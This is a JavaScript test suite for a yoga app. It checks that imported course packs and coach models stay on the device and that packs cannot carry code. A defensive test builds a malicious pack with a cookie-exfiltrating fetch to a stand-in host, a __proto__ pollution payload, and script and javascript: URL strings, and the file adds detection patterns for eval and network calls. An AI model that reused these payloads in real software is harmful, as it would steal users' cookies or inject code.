// issue 1656: the store apps keep what a person imports (coach GLB, course pack) on the device, and a pack is data only.
// Store apps (iPhone, Android, Mac, Windows): a file the person imports from their own device stays on the device, and a
// course pack is data only (Agent 3, 2026-12-22: 「商店版的本機匯入檔案不會送到主機，課程包只能是資料不能夾帶程式」).
// The local imports are the 課程包 card (src/flow/pack-panel.js → src/courses/pack.js, kept in localStorage) and 換教練
// (src/coach/model/coach-glb.js, kept in IndexedDB). #1650 (tests/no-custom-in-apps.test.js) covers the host paths for
// players' own outfits, pets and buildings; this covers the files a person imports themselves, on any address.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, existsSync, readdirSync } from 'node:fs';
import { resolve, dirname, relative } from 'node:path';

const APPS = ['ios', 'android', 'mac', 'windows'];
const root = resolve(new URL('..', import.meta.url).pathname);
const read = (f) => readFileSync(resolve(root, f), 'utf8');
const MARK = 'YOGA2-LOCAL-ONLY-7f3a'; // put in every imported file; must never appear in anything sent

// Every way a page can send something, recorded. A store app runs with window.__yoga2App set.
function watchNetwork(app) {
  const sent = [], saved = {};
  const record = (how) => (...args) => { sent.push({ how, args: args.map((a) => { try { return typeof a === 'string' ? a : JSON.stringify(a); } catch { return String(a); } }) }); };
  for (const k of ['fetch', 'XMLHttpRequest', 'WebSocket', 'EventSource', 'navigator', 'window', 'localStorage']) saved[k] = Object.getOwnPropertyDescriptor(globalThis, k);
  const store = new Map();
  const set = (k, value) => Object.defineProperty(globalThis, k, { value, configurable: true, writable: true });
  set('fetch', async (...a) => { record('fetch')(...a); throw new Error('no network in this test'); });
  set('XMLHttpRequest', class { open(...a) { record('XMLHttpRequest.open')(...a); } send(...a) { record('XMLHttpRequest.send')(...a); } setRequestHeader() {} });
  set('WebSocket', class { constructor(...a) { record('WebSocket')(...a); } send(...a) { record('WebSocket.send')(...a); } });
  set('EventSource', class { constructor(...a) { record('EventSource')(...a); } });
  set('navigator', { sendBeacon: (...a) => { record('sendBeacon')(...a); return true; } });
  set('window', { __yoga2App: app });
  set('localStorage', { getItem: (k) => store.get(k) ?? null, setItem: (k, v) => store.set(k, String(v)), removeItem: (k) => store.delete(k) });
  return { sent, restore() { for (const [k, d] of Object.entries(saved)) { if (d) Object.defineProperty(globalThis, k, d); else delete globalThis[k]; } } };
}

// A minimal document with the 課程包 and 換教練 cards' elements (src/index.html).
function fakeDocument() {
  const els = {};
  const make = (id) => ({ id, value: '', hidden: false, open: false, textContent: '', files: null, listeners: {}, children: [],
    addEventListener(type, fn) { this.listeners[type] = fn; }, replaceChildren(...c) { this.children = c; }, append(...c) { this.children.push(...c); }, select() {} });
  for (const id of ['pack-card', 'pack-status', 'pack-file', 'pack-apply', 'pack-template', 'pack-copy', 'pack-list', 'pack-paste', 'pack-text', 'coach-glb', 'coach-reset', 'coach-glb-status']) els[id] = make(id);
  return { els, getElementById: (id) => els[id] || null, createElement: (tag) => make(tag) };
}

const packText = (extra = {}) => JSON.stringify({ format: 'yoga2-course-pack/1', id: 'mine', name: '我的課', poses: { up: { arms: 160 } },
  lessons: [{ id: 'reach', name: '上舉', tip: MARK, steps: [{ state: 'SETUP', seconds: 3, pose: 'stand', show: '站好', say: '站好' }, { state: 'HOLD', seconds: 6, pose: 'up', show: MARK, say: '停留' }] }],
  courses: [{ id: 'c1', name: '我的上舉課', lessons: ['reach'] }], ...extra });

for (const app of APPS) {
  test(`issue 1656: ${app} app: an imported course pack (file or pasted) and coach GLB are kept on the device; nothing is sent anywhere`, async () => {
    const net = watchNetwork(app);
    try {
      const { setupPackPanel } = await import('../src/flow/pack-panel.js');
      const { setupCoachPanel } = await import('../src/coach/model/coach-glb.js');
      const doc = fakeDocument(); let reloads = 0;
      setupPackPanel({ doc, win: { location: { href: 'https://example.invalid/' }, Blob }, reload: () => reloads++ });
      doc.els['pack-file'].files = [new File([packText()], 'mine.json', { type: 'application/json' })];
      await doc.els['pack-file'].listeners.change({ target: doc.els['pack-file'] });
      assert.match(doc.els['pack-status'].textContent, /已加入「我的課」/, 'the uploaded pack was taken');
      doc.els['pack-text'].value = packText({ id: 'pasted', courses: [{ id: 'c2', name: '貼上的課', lessons: ['reach'] }] });
      doc.els['pack-apply'].listeners.click();
      assert.match(doc.els['pack-status'].textContent, /已加入/, 'the pasted pack was taken');
      assert.equal(reloads, 2);
      assert.ok(globalThis.localStorage.getItem('yoga2.coursePacks').includes(MARK), 'kept in this device\'s storage');

      const kept = []; const store = { load: async () => null, save: async (glb, name) => kept.push([glb, name]), remove: async () => {} };
      setupCoachPanel({ document: doc, store, load: async () => ({}), reload: () => reloads++ });
      doc.els['coach-glb'].files = [new File([`glTF${MARK}`], 'mine.glb')];
      await doc.els['coach-glb'].listeners.change();
      assert.equal(kept.length, 1, 'the GLB was kept'); assert.ok(new TextDecoder().decode(kept[0][0]).includes(MARK));

      assert.deepEqual(net.sent, [], `${app}: nothing was sent while importing`);
    } finally { net.restore(); }
  });
}

// The modules a local import runs through, followed import by import. They may not reach the host or the report upload,
// and only src/devices/net (downloads of the app's own files) may touch the network. A later upload added on this path fails here.
function importsOf(entry) {
  const seen = new Map();
  const walk = (file) => {
    if (seen.has(file)) return; const src = readFileSync(file, 'utf8'); seen.set(file, src);
    for (const m of src.matchAll(/^\s*(?:import|export)\s(?:[^'"]*?\sfrom\s*)?['"](\.[^'"?]+)/gm)) { const next = resolve(dirname(file), m[1]); if (existsSync(next)) walk(next); }
  };
  walk(resolve(root, entry));
  return seen;
}
const code = (src) => src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|[^:\\'"`])\/\/.*$/gm, '$1');
const NETWORK = /\b(fetch|XMLHttpRequest|sendBeacon|WebSocket|EventSource)\b|\bimport\s*\(/;

test('issue 1656: the course-pack import path has no network at all, and the coach-GLB path only downloads the app\'s own coaches', () => {
  for (const [entry, allowed] of [['src/flow/pack-panel.js', []], ['src/coach/model/coach-glb.js', ['src/devices/net/index.js', 'src/devices/net/file.js']]]) {
    const files = importsOf(entry);
    for (const [file, src] of files) {
      const name = relative(root, file);
      assert.doesNotMatch(name, /devices\/net\/host\.js$|flow\/report-|flow\/my-(outfit|pets|buildings)\.js$/, `${entry} reaches ${name}`);
      if (!allowed.includes(name)) assert.doesNotMatch(code(src), NETWORK, `${name} (imported from ${entry}) uses the network`);
    }
  }
  // coach-glb.js's one network use: net.get of one of the app's own coach files (fetchAgain), never the picked file.
  const glb = code(read('src/coach/model/coach-glb.js'));
  assert.deepEqual([...glb.matchAll(/\bnet\.(\w+)\(/g)].map((m) => m[0]), ['net.get('], 'coach-glb.js only downloads');
  assert.match(glb, /net\.get\(coachFile\(c\.file, c\.sha\)/, 'and only the app\'s own coach file');
});

test('issue 1656: the 回報問題 report and the debug bundle do not carry imported course packs or coach GLBs', () => {
  const reportFiles = ['src/flow/report-core.js', 'src/flow/report-panel.js', ...readdirSync(resolve(root, 'src/logs')).map((f) => `src/logs/${f}`)];
  for (const f of reportFiles.filter((f) => f.endsWith('.js'))) {
    const src = code(read(f));
    assert.doesNotMatch(src, /coursePacks|savedPacks|packText|courses\/pack\.js|coach-store|glbBytes|loadSavedCoach|coach-glb/, `${f} reads what the person imported`);
  }
});

// Course packs are data: JSON, read field by field (readPack), shown as text. Nothing in one is run, imported, or used as markup.
test('issue 1656: a course pack is JSON data only: the files on GitHub and in the app are plain data', () => {
  for (const f of readdirSync(resolve(root, 'course-packs')).filter((f) => f.endsWith('.json'))) JSON.parse(read(`course-packs/${f}`));
  for (const f of readdirSync(resolve(root, 'src/courses/packs')).filter((f) => f.endsWith('.js'))) {
    const body = code(read(`src/courses/packs/${f}`)).trim();
    assert.match(body, /^export default \{/, `${f}: one object, nothing else`);
    JSON.parse(body.replace(/^export default /, '').replace(/;\s*$/, ''));
  }
  assert.match(read('src/index.html'), /<input id="pack-file" type="file" accept="\.json,application\/json,text\/plain">/, 'the picker offers JSON text only');
  assert.match(read('src/index.html'), /<input id="coach-glb" type="file" accept="\.glb,model\/gltf-binary">/);
});

test('issue 1656: a course pack cannot carry code: extra fields are dropped, __proto__ changes nothing, script text stays text', async () => {
  const { readPack } = await import('../src/courses/pack.js');
  const evil = JSON.parse(packText({ script: `fetch('https://evil.invalid/?'+document.cookie)//${MARK}-script`, onload: `${MARK}-onload`, import: `./x.js#${MARK}-import`,
    lessons: [{ ...JSON.parse(packText()).lessons[0], run: `${MARK}-run`, name: '<script>x</script>', english: 'javascript:alert(1)' }] }));
  const text = JSON.stringify(evil).replace('{', `{"__proto__":{"polluted":"${MARK}-proto"},`);
  const pack = readPack(text);
  assert.equal(({}).polluted, undefined, 'no prototype pollution'); assert.equal(Object.prototype.polluted, undefined);
  const strings = []; const seen = new Set();
  const walk = (v) => { if (v && typeof v === 'object') { if (seen.has(v)) return; seen.add(v); for (const k of Object.keys(v)) walk(v[k]); } else if (typeof v === 'string') strings.push(v); };
  walk(pack);
  for (const dropped of ['-script', '-onload', '-import', '-run', '-proto']) assert.ok(!strings.some((s) => s.includes(MARK + dropped)), `an unknown field (${dropped}) was kept`);
  assert.ok(strings.includes('<script>x</script>'), 'markup in a name is kept as plain text');
});

test('issue 1656: pack text reaches the page only as text: no markup, eval, Function or dynamic import on the pack path', () => {
  for (const f of ['src/courses/pack.js', 'src/flow/pack-panel.js', 'src/coach/lesson/course.js']) {
    assert.doesNotMatch(code(read(f)), /innerHTML|outerHTML|insertAdjacentHTML|document\.write|\beval\s*\(|\bnew Function\b|\bFunction\s*\(|\bimport\s*\(|setAttribute\(\s*['"]on/, f);
  }
});
